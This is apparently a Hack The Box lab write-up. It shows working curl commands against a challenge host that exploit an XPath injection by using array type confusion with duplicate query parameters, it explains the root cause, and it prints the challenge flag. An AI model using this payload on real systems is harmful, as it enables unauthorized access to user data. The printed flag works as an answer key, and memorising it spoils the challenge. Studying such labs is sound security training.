# TreaPortal :  POC.md

## Proof of Concept

**Flag:** `HTB{a547b3b7113c9923a911b9e611f8d7b0}`

### Prerequisites
- Python 3 with `requests` module
- Target: `http://154.57.164.65:35961`

### Steps

**1. Register an employee account**
```bash
curl -X POST http://154.57.164.65:35961/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","email":"attacker@trea.htb","password":"password123"}'
```

**2. Log in to obtain a JWT**
```bash
curl -X POST http://154.57.164.65:35961/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@trea.htb","password":"password123"}'
```
Response contains `jwt` token.

**3. Exploit the XPath injection via array type confusion**
Send duplicate `?username=` parameters to create a JavaScript array. Element 1 (`attacker`) sits inside the XPath string literal; element 2 (`' or '1'='1`) closes the string and injects an always-true condition.

```bash
curl "http://154.57.164.65:35961/api/user?username=attacker&username='%20or%20'1'='1" \
  -H "Authorization: Bearer <JWT_TOKEN>"
```

### Expected Response
```json
{
  "username": "admin",
  "email": "admin@trea.htb",
  "salary": 15000,
  "role": "administrator",
  "flag": "HTB{a547b3b7113c9923a911b9e611f8d7b0}"
}
```

### Automated Exploit
Run `exploit.py`:
```bash
cd /home/scop/Documents/htb-treportal
python3 exploit.py
```

### Root Cause (One Line)
`Array.prototype.includes()` checks exact element equality (not substring), so array-split injection payloads bypass both the `typeof` 403 guard and the XPath denylist; array `toString()` comma-join places the comma inside the XPath string literal while a `'` in the second element closes the template's opening quote, enabling `or '1'='1'` injection that matches all users :  `select1` returns admin first.
